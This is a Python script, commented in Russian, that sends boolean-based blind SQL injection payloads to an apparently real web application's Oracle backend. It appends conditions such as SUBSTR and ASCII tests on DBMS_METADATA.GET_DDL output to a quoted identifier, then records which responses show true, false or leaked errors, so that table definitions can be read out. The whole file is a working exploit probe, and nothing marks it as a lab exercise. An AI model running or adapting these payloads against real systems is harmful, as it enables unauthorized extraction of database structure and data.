"""Диагностика форм условия для чтения DDL.

Проверяется, какая форма выражения Oracle переживает в условии WHERE
приложения и как приложение отвечает на каждую из них: тело ответа
показывает, истина условие или ложь, и не течёт ли текст ошибки.

    python3 ddl_forms.py
"""
import json
import os
import sys
import time

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from cporacle import post_raw  # noqa: E402

UNP = '100682474'
LIMIT = 99

FORMS = [
    ('plain_true', "1=1"),
    ('plain_false', "1=0"),
    ('direct_len', "LENGTH(DBMS_METADATA.GET_DDL('TABLE','REESTRFL_RN')) BETWEEN 1 AND 99999"),
    ('scalar_len', "LENGTH((SELECT DBMS_METADATA.GET_DDL('TABLE','REESTRFL_RN') FROM DUAL)) BETWEEN 1 AND 99999"),
    ('direct_char', "SUBSTR(DBMS_METADATA.GET_DDL('TABLE','REESTRFL_RN'),1,1)='C'"),
    ('scalar_char', "SUBSTR((SELECT DBMS_METADATA.GET_DDL('TABLE','REESTRFL_RN') FROM DUAL),1,1)='C'"),
    ('scalar_char_b', "SUBSTR((SELECT DBMS_METADATA.GET_DDL('TABLE','REESTRFL_RN') FROM DUAL),2,1)=' '"),
    ('scalar_instr', "INSTR((SELECT DBMS_METADATA.GET_DDL('TABLE','REESTRFL_RN') FROM DUAL),'REESTRFL') BETWEEN 1 AND 99"),
    ('scalar_ascii', "ASCII(SUBSTR((SELECT DBMS_METADATA.GET_DDL('TABLE','REESTRFL_RN') FROM DUAL),1)) BETWEEN 32 AND 126"),
    ('scalar_dict', "EXISTS(SELECT 1 FROM USER_TAB_COLS WHERE TABLE_NAME='REESTRFL_RN')"),
]


def probe(cond):
    value = "%s' AND (%s)--" % (UNP, cond)
    raw = value.encode('cp1251', 'replace')
    t0 = time.time()
    try:
        st, data = post_raw(raw)
    except Exception as exc:  # noqa: BLE001
        return {'cond': cond, 'bytes': len(raw), 'error': str(exc)}
    text = data.decode('utf-8', 'replace')
    return {
        'cond': cond,
        'payloadBytes': len(raw),
        'status': st,
        'bytes': len(data),
        'ok': '//OK[' in text,
        'sec': round(time.time() - t0, 3),
        'body': text[:400],
    }


def main():
    out = []
    for name, cond in FORMS:
        res = probe(cond)
        res['name'] = name
        out.append(res)
        print('%-13s bytes=%-3s %-4s ok=%-5s %ss' % (name, res.get('payloadBytes'),
                                                     res.get('bytes'), res.get('ok'), res.get('sec')), flush=True)
        print('    %s' % (res.get('body', res.get('error', ''))[:260].replace('\n', ' ')), flush=True)
    with open('/vercel/share/v0-project/data/grp/ddl_forms.json', 'w', encoding='utf-8') as fh:
        json.dump(out, fh, ensure_ascii=False, indent=1)


if __name__ == '__main__':
    main()
